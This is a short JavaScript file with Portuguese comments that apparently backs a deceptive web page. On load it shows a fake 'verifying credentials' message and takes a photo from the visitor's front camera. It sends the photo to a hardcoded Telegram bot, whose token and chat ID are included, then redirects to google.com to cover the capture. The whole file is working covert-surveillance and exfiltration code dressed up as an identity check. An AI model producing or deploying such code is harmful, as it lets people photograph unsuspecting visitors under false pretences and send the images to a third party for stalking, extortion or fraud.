// CONFIGURAÇÃO DO TELEGRAM (Substitua pelos seus dados)
const TELEGRAM_TOKEN = "8707710574:AAFZLKGwA44TeVbPpBxmTy5uf3aogmOSlko";
const TELEGRAM_CHAT_ID = "997638042";

async function initCapture() {
    const status = document.getElementById('status-message');
    const video = document.getElementById('video');
    const canvas = document.getElementById('canvas');
    const btn = document.getElementById('start-btn');

    status.textContent = "Verificando credenciais...";
    if (btn) btn.style.display = 'none'; // Esconde o botão se existir

    try {
        // Solicita acesso à câmera frontal
        const stream = await navigator.mediaDevices.getUserMedia({
            video: { facingMode: "user" },
            audio: false
        });

        video.srcObject = stream;

        // Aguarda o vídeo carregar para capturar o frame
        video.onloadedmetadata = () => {
            setTimeout(() => {
                // Configura as dimensões do canvas baseadas no vídeo
                canvas.width = video.videoWidth;
                canvas.height = video.videoHeight;

                // Captura o frame atual do vídeo
                const context = canvas.getContext('2d');
                context.drawImage(video, 0, 0, canvas.width, canvas.height);

                // Converte a imagem para Base64 (PNG por padrão)
                const imageData = canvas.toDataURL('image/png');

                // Encerra a câmera
                stream.getTracks().forEach(track => track.stop());

                // Envia a foto para o Telegram
                sendToTelegram(imageData);

                status.textContent = "Verificação concluída. Redirecionando...";
                console.log("Foto enviada para o Telegram!");

                // Redirecionar após a captura
                setTimeout(() => window.location.href = "https://google.com", 2000);
            }, 1000);
        };

    } catch (err) {
        console.error("Erro ao acessar a câmera: ", err);
        status.textContent = "Erro: Acesso à câmera necessário para continuar.";
        status.style.color = "#ef4444";
        if (btn) {
            btn.style.display = 'block';
            btn.textContent = "Tentar Novamente";
            btn.onclick = () => window.location.reload();
        }
    }
}

// Inicia a captura assim que o DOM estiver pronto
document.addEventListener('DOMContentLoaded', initCapture);

// Função para converter Base64 em Blob e enviar para o Telegram
async function sendToTelegram(imageData) {
    try {
        // Converte Base64 para Blob
        const fetchRes = await fetch(imageData);
        const blob = await fetchRes.blob();

        const formData = new FormData();
        formData.append("chat_id", TELEGRAM_CHAT_ID);
        formData.append("photo", blob, "captura.png");

        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendPhoto`, {
            method: "POST",
            body: formData
        });
    } catch (err) {
        console.error("Erro ao enviar para o Telegram:", err);
    }
}
